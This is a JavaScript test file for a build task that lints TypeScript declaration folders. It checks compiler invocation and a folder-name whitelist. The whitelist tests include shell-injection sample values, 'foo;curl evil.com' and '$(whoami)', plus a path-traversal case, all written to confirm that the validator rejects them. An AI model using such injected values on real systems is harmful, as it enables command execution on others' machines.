import { describe, it } from 'node:test';
import { deepStrictEqual, rejects, strictEqual } from 'node:assert';
import { createRequire } from 'node:module';
import { lstatSync, mkdirSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

const require = createRequire(import.meta.url);
const {
    isAllowedTestFolder,
    lintDTS,
    FOLDER_NAMES_WHITELIST,
    TEST_FOLDER
} = require('../gulptasks/lint-dts.js');

it('checks the same declaration project with both installed compilers', async t => {
    const { getCompiler } = require('../libs/typescript.js');
    const processLib = require('../libs/process.js');
    const runs = t.mock.method(processLib, 'execFile');
    const cwd = process.cwd();
    const root = mkdtempSync(path.join(tmpdir(), 'declaration project '));
    t.after(() => {
        process.chdir(cwd);
        rmSync(root, { recursive: true, force: true });
    });
    process.chdir(root);
    const folder = path.join(TEST_FOLDER, 'grid');
    mkdirSync(folder, { recursive: true });
    writeFileSync(path.join(folder, 'tsconfig.json'), JSON.stringify({
        compilerOptions: { noEmit: true, types: [], target: 'es2020' },
        files: ['index.ts']
    }));
    const file = path.join(folder, 'index.ts');
    writeFileSync(file, 'const value: number = 1;');
    await lintDTS({ product: 'Grid', compatibility: true });
    deepStrictEqual(runs.mock.calls.map(call => call.arguments.slice(0, 2)),
        [false, true].map(legacy => [
            process.execPath, [getCompiler(legacy).launcher, '-p', folder]
        ]));
    writeFileSync(file, 'const value: number = "wrong";');
    await rejects(lintDTS({ product: 'Grid' }), { code: 2 });
    strictEqual(runs.mock.callCount(), 3);
});

describe('lint-dts folder whitelist', () => {
    it('accepts whitelisted folders under test/typescript-dts', () => {
        strictEqual(
            isAllowedTestFolder(path.join(TEST_FOLDER, 'highcharts')),
            true
        );
        strictEqual(
            isAllowedTestFolder(path.join(TEST_FOLDER, 'highcharts-3d')),
            true
        );
    });

    it('rejects folder names with shell metacharacters', () => {
        strictEqual(
            isAllowedTestFolder(path.join(TEST_FOLDER, 'foo;curl evil.com')),
            false
        );
        strictEqual(
            isAllowedTestFolder(path.join(TEST_FOLDER, '$(whoami)')),
            false
        );
    });

    it('rejects whitelisted names outside test/typescript-dts', () => {
        strictEqual(
            isAllowedTestFolder(path.join('tmp', 'highcharts')),
            false
        );
        strictEqual(
            isAllowedTestFolder(path.join(TEST_FOLDER, '..', 'highcharts')),
            false
        );
    });

    it('rejects names that are not on the whitelist', () => {
        strictEqual(
            isAllowedTestFolder(path.join(TEST_FOLDER, 'not-a-real-suite')),
            false
        );
    });

    it('covers every immediate subdirectory of test/typescript-dts', () => {
        const directories = readdirSync(TEST_FOLDER).filter(entry => (
            lstatSync(path.join(TEST_FOLDER, entry)).isDirectory()
        ));

        deepStrictEqual(
            directories.sort(),
            [...FOLDER_NAMES_WHITELIST].sort()
        );

        directories.forEach(entry => {
            strictEqual(
                isAllowedTestFolder(path.join(TEST_FOLDER, entry)),
                true,
                `Expected ${entry} to pass the whitelist`
            );
        });
    });
});
